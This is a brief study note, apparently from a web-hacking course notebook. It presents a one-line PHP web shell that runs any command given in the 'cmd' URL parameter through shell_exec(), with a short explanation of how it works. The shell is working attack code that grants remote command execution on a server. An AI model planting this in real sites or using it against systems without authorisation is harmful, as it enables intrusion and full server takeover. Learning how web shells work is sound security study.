#web #programming 

As PHP is still the most common server side scripting language, let's have a look at some simple code for this.

In a very basic one line format:

`<?php echo "<pre>" . shell_exec($_GET["cmd"]) . "</pre>"; ?>`

This will take a GET parameter in the URL and execute it on the system with `shell_exec()`. Essentially, what this means is that any commands we enter in the URL after `?cmd=` will be executed on the system -- be it Windows or Linux. The "pre" elements are to ensure that the results are formatted correctly on the page.

Let's see this in action:![[Pasted image 20230914011535.png]]
